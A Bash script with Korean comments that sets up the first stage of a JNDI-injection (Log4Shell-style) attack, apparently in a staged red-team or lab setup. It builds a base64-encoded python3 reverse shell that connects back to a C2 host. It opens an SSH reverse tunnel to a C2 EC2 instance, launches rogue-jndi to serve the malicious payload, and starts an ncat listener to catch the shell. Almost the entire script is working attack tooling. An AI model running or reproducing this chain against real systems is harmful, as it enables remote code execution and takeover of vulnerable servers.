#!/bin/bash
# ============================================================
# 1단계 — SSH 리버스 터널 + rogue-jndi + 리스너 기동
# ============================================================
# 순서: 이 스크립트를 먼저 실행 → 02-send-jndi-payload.sh 실행
# tmux 세션 3개를 띄운다 (tunnel, jndi, listener).
# 종료: tmux kill-session -t stage1
#
# 페이로드: rogue-jndi + python3 base64 리버스셸.
# bash Runtime.exec()는 리다이렉션 문제로 실패 — python3이 확실하다 (2026-12-08 실측).
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# targets.env 로드
ENV_FILE="$SCRIPT_DIR/../common/targets.env"
if [ ! -f "$ENV_FILE" ]; then
  echo "[!] $ENV_FILE 없음. targets.env.example을 복사하여 채우세요."
  exit 1
fi
source "$ENV_FILE"

ROGUEJNDI_JAR="/opt/rogue-jndi/target/RogueJndi-1.1.jar"

# python3 리버스셸 페이로드 (base64)
PY_PAYLOAD="import socket,subprocess,os;s=socket.socket();s.connect((\"${C2_EC2_PRIVATE}\",${KALI_LISTEN_PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])"
B64_PAYLOAD=$(echo -n "$PY_PAYLOAD" | base64 -w0)
JNDI_CMD="python3 -c exec(__import__('base64').b64decode(b'${B64_PAYLOAD}').decode())"

echo "=============================================="
echo " 1단계: SSH 리버스 터널 + rogue-jndi"
echo "=============================================="
echo " C2 EC2 EIP : $C2_EC2_EIP"
echo " C2 EC2 내부: $C2_EC2_PRIVATE"
echo " LDAP 포트  : $KALI_LDAP_PORT → C2:$KALI_LDAP_PORT"
echo " HTTP 포트  : $KALI_HTTP_PORT → C2:$KALI_HTTP_PORT"
echo " 리스너 포트: $KALI_LISTEN_PORT → C2:$KALI_LISTEN_PORT"
echo " 페이로드   : python3 base64 리버스셸"
echo "=============================================="

# 사전 확인
if [ ! -f "$ROGUEJNDI_JAR" ]; then
  echo "[!] rogue-jndi 빌드가 필요합니다."
  echo "    cd /opt/rogue-jndi && mvn clean package -q -DskipTests"
  exit 1
fi

# tmux 세션 생성
tmux kill-session -t stage1 2>/dev/null || true
tmux new-session -d -s stage1 -n tunnel

# 1. SSH 리버스 터널 (0.0.0.0 바인드 — C2 EC2가 웹 EC2 요청을 수신)
echo "[1] SSH 리버스 터널 (tmux:tunnel)..."
tmux send-keys -t stage1:tunnel \
  "ssh -N \
   -R 0.0.0.0:${KALI_LDAP_PORT}:localhost:${KALI_LDAP_PORT} \
   -R 0.0.0.0:${KALI_HTTP_PORT}:localhost:${KALI_HTTP_PORT} \
   -R 0.0.0.0:${KALI_LISTEN_PORT}:localhost:${KALI_LISTEN_PORT} \
   -i ${C2_SSH_KEY} \
   ubuntu@${C2_EC2_EIP}" C-m

# 2. rogue-jndi (LDAP + HTTP 통합) — python3 리버스셸
echo "[2] rogue-jndi 서버 (tmux:jndi)..."
tmux new-window -t stage1 -n jndi
tmux send-keys -t stage1:jndi \
  "java -jar $ROGUEJNDI_JAR \
   --command \"${JNDI_CMD}\" \
   --hostname ${C2_EC2_PRIVATE} \
   --ldapPort ${KALI_LDAP_PORT} \
   --httpPort ${KALI_HTTP_PORT}" C-m

# 3. 리버스셸 리스너
echo "[3] 리버스셸 리스너 (tmux:listener)..."
tmux new-window -t stage1 -n listener
tmux send-keys -t stage1:listener \
  "ncat -lvnp ${KALI_LISTEN_PORT}" C-m

echo ""
echo "=============================================="
echo " 준비 완료! tmux attach -t stage1 으로 확인"
echo " 창 3개: tunnel | jndi | listener"
echo " 다음: bash 02-send-jndi-payload.sh"
echo "=============================================="
